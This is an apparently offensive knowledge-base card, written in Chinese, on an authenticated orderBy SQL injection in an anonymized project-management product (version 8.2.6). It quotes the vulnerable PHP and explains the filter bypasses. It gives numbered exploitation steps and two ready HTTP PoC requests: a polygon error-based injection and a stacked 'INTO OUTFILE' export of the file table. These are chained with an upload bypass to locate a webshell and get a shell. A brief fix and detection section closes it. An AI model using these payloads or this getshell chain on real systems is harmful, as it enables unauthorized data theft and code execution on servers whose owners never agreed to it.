---
id: web-generic-sqli-product-updateorder-orderby-stacked-outfile-file-table-shell-locate
title: 某项目管理软件 8.2.6 后台 product-updateorder 的 orderBy SQL 注入：DAO::orderBy 把 | 和 _ 替换成空格后分词加反引号拼接，orderBy 含 order 即过检查，polygon 报错或 PDO 多语句堆叠 INTO OUTFILE 导出 file 表定位 xxxx.php\x81 上传马
type: scenario
domain: web
path: web/generic/sqli
technique: product-updateorder-orderby-stacked-outfile-file-table
tags:
- php
- sqli
- order-by
- stacked-query
- into-outfile
- pdo
- error-based
- polygon
- webshell
- file-table
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1522
  verified_at: '2026-12-22T10:16:45+08:00'
  notes: 已对照原文核对：DAO::orderBy 把 |/_ 替换为空格、stripos limit 分段、按空格分词并给字段加反引号后拼接；updateOrder 要求 orderBy 含 order；polygon 报错 payload 与 PDO 多语句 orderBy=`order`;select * from file into outfile d:/2 堆叠 payload 均与原文逐字一致；配合上传 xxxx.php\x81 反查文件名闭环成立；原文只给测试版本 8.2.6/9.1，未设 affected_versions；dedup_review 与同 sink 既有卡的差异成立，append_scenario 合理；5 张外链图未下载，依据正文文字核对；产品名已匿名化。
url: /docs/web/generic/sqli/web-generic-sqli-product-updateorder-orderby-stacked-outfile-file-table-shell-locate/
draft: false
kb_aliases:
- product-updateorder orderBy 注入
- DAO orderBy 下划线替换空格
- orderBy polygon 报错注入
- orderBy 堆叠 INTO OUTFILE 导出 file 表
- PDO 多语句 INTO OUTFILE
- orderBy 注入配合上传马
---

## 一句话结论

某项目管理软件 8.2.6 后台 `module/product/control.php` 的 `updateOrder()` 把 POST 的 `orderBy` 直接传给 `DAO::orderBy()`；后者只把 `|` 和 `_` 替换为空格、按 `limit` 截断、给字段加反引号后就把整串拼进 `ORDER BY`，只要 `orderBy` 里含子串 `order` 就能通过 `strpos($orderBy, 'order')` 检查。用 `` `order`and/**/polygon((select/**/*/**/from(select/**/*/**/from(select/**/user())a)b))%23 `` 可报错注入；因底层用 PDO 且可多语句执行，`orderBy=`order`;select/**/*/**/from/**/file/**/into/**/outfile/**/'d:/2'#` 可堆叠把 `file` 表导出成文件，用来反查后台上传的 `xxxx.php\x81` 马的文件名，从而 getshell。

## 原理

- **sink：`lib/base/dao/dao.class.php::orderBy($order)`**（原文片段）：
  ```php
  $order = str_replace(array('|', '', '_'), ' ', $order);
  $pos    = stripos($order, 'limit');
  $orders = $pos ? substr($order, 0, $pos) : $order;
  $limit  = $pos ? substr($order, $pos) : '';
  $orders = explode(',', $orders);
  foreach($orders as $i => $order) {
      $orderParse = explode(' ', trim($order));
      foreach($orderParse as $key => $value) {
          $value = trim($value);
          if(empty($value) or strtolower($value) == 'desc' or strtolower($value) == 'asc') continue;
          $field = $value;
          if(strpos($value, '.') !== false) list($table, $field) = explode('.', $field);
          if(strpos($field, '(') === false and strpos($field, '`') === false) $field = "`$field`";
          $orderParse[$key] = isset($table) ? $table . '.' . $field : $field;
          unset($table);
      }
      $orders[$i] = join(' ', $orderParse);
  }
  $order = join(',', $orders) . ' ' . $limit;
  $this->sql .= ' ' . DAO::ORDERBY . " $order";
  ```
  - 处理只是把 `|`、`_` 换成空格，按空格分词，字段名不含 `(` 或反引号时用反引号包裹，然后整段拼进 SQL —— 没有白名单、没有参数化。
  - 由此得出原文的约束：**不要出现空格**（用 `/**/` 代替）、**不要出现点**（会被当 `table.field` 拆分）、**不要出现下划线**（被替换成空格，表名/字段名带 `_` 就写不出）、`order by` 之后不能 `union`、可以报错或盲注。
- **入口：`module/product/control.php::updateOrder()`**：
  ```php
  $idList   = explode(',', trim($this->post->products, ','));
  $orderBy  = $this->post->orderBy;
  if(strpos($orderBy, 'order') === false) return false;
  $products = $this->dao->select('id,`order`')->from(TABLE_PRODUCT)->where('id')->in($idList)->orderBy($orderBy)->fetchPairs('order', 'id');
  ```
  只要 `orderBy` 含子串 `order` 就进入 `orderBy()`；用 `` `order` `` 作前缀即可满足（反引号让字段名不再被加反引号，也不含 `_`）。
- **报错注入 payload**：`` `order`and/**/polygon((select/**/*/**/from(select/**/*/**/from(select/**/user())a)b))%23 `` —— `%23` 即 `#`，注释掉 SQL 尾部；`polygon()` 在子查询返回多行/类型不符时把数据带进 MySQL 错误信息（经典 polygon 报错注入）。
- **堆叠写文件**：该系统用 PDO 访问数据库且允许一次执行多条语句（原文提到“PDO 可以多语句执行的特性”），所以 `` `order`;select/**/*/**/from/**/file/**/into/**/outfile/**/'d:/2'# `` 能执行第二条语句，把 `file` 表（上传文件记录，含 `pathname`）导出到 `d:/2`。
- **与上传配合（一定条件 getshell）**：后台上传 `xxxx.php\x81`（尾部 `\x80-\x99` 字节绕过扩展名检查，见关联卡）后，上传响应因 `json_encode` 遇非法 UTF-8 失败而不返回路径；用上面的堆叠注入把 `file` 表导出，读导出文件拿到落盘文件名，再访问该 PHP 文件即 getshell。
- **原文的条件限制**：MySQL 当前账户有文件操作（FILE）权限；数据库表名无前缀（如 `file`）；至少有一个可以上传文件的后台账号。原文测试版本 8.2.6，最新 9.1 不行，其它版本未测试。

## 触发条件

- 目标为原文测试的 8.2.6 版本（9.1 不行，其它未测）。
- 拥有后台会话（`product-updateorder` 属后台动作）。
- MySQL 账号有 FILE 权限、`secure_file_priv` 允许写入；PDO 允许多语句执行（堆叠）。
- 数据库表名无前缀；注入要用的表名/字段名不含下划线（`_` 会被替换为空格）。
- 至少有一个能上传文件的后台账号（用于配合上传马）。

## 利用步骤

1. 登录后台，确认版本为 8.2.6（9.1 不行）。
2. 报错注入验证：POST `products=1,2&orderBy=`order`and/**/polygon((select/**/*/**/from(select/**/*/**/from(select/**/user())a)b))%23` 到 `/product-updateorder.html`，看返回是否带数据库报错数据。
3. 后台上传 `xxxx.php\x81`（`\x81` 取 `\x80-\x99` 任一字节）绕过扩展名检查；因响应 `json_encode` 失败拿不到文件地址。
4. 堆叠写文件：POST `products=1,2&orderBy=`order`;select/**/*/**/from/**/file/**/into/**/outfile/**/'d:/2'#`，把 `file` 表导出到 `d:/2`。
5. 访问/读取导出文件，找到刚上传文件的 `pathname`，拼接上传目录 URL 访问该 PHP 文件，getshell。

## PoC

```text
POST /product-updateorder.html HTTP/1.1
Host: <target>
Cookie: <后台会话>

products=1,2&orderBy=`order`and/**/polygon((select/**/*/**/from(select/**/*/**/from(select/**/user())a)b))%23
```

```text
POST /product-updateorder.html HTTP/1.1
Host: <target>
Cookie: <后台会话>

products=1,2&orderBy=`order`;select/**/*/**/from/**/file/**/into/**/outfile/**/'d:/2'#
```

说明：`orderBy` 必须含子串 `order`（`strpos` 检查），`` `order` `` 同时满足该检查并避免被再加反引号；空格一律用 `/**/` 代替；表名/字段名不能带 `_`。原文的 outfile 路径写作 `d:/2`，要“访问文件”读它需该路径可被 Web 或其它方式读取（原文未展开，截图未本地化）。

## 变体与关联

- 同产品同 sink 既有卡：[[web-generic-sqli-zentao-block-orderby-limit-into-outfile-webshell]]（同一 `DAO::orderBy()`，但入口是前台 `block` 模块 `getblockdata` 的 `orderBy`，走 `limit` 段未过滤的堆叠 `SET @SQL=0x...;PREPARE...`；本卡是后台 `product-updateorder`，走 `|`/`_` 替换 + 反引号 + `/**/` + `polygon` 报错 / `;select ... into outfile` 堆叠，触发条件与 payload 明显不同）。
- 同文上传原语：[[web-generic-file-upload-filename-trailing-byte-0x80-0x99-extension-bypass-json-encode-fail]]（`xxxx.php\x81` 尾字节绕过扩展名检查 + `json_encode` 失败不回显路径）。
- 关联：同产品其它 SQL 注入入口见 [[web-generic-sqli-zentao-router-setversion-account-preath]]、[[web-generic-sqli-zentao-search-words-against-like]]。
- 变体：`orderBy` 被 `str_replace('_', ' ')` 破坏时，可先用 `polygon`/`extractvalue` 报错注入拿数据，或用 `INTO OUTFILE` 导出整表到文件（避开对字段名的引用）。
- 边界：版本升级（9.1 不行）、PDO 禁用多语句、MySQL 无 FILE 权限或 `secure_file_priv` 限制、表名带前缀、上传点关闭时链断。

## 检测与防御

- 修复：`orderBy()` 不得把用户输入拼进 SQL；排序字段应做白名单映射（字段名 + asc/desc 枚举），`limit` 用整数校验；全站参数化查询。
- 加固：数据库账号去掉 FILE 权限并设置 `secure_file_priv`；关闭 PDO 多语句（`PDO::MYSQL_ATTR_MULTI_STATEMENTS => false`）；上传目录禁执行、上传校验改白名单 + 重命名。
- 检测：`product-updateorder` 请求的 `orderBy` 含 `/**/`、`polygon`、`;`、`into outfile`、反引号、`#`；MySQL 日志出现 `INTO OUTFILE`；Web 目录出现新增文件。
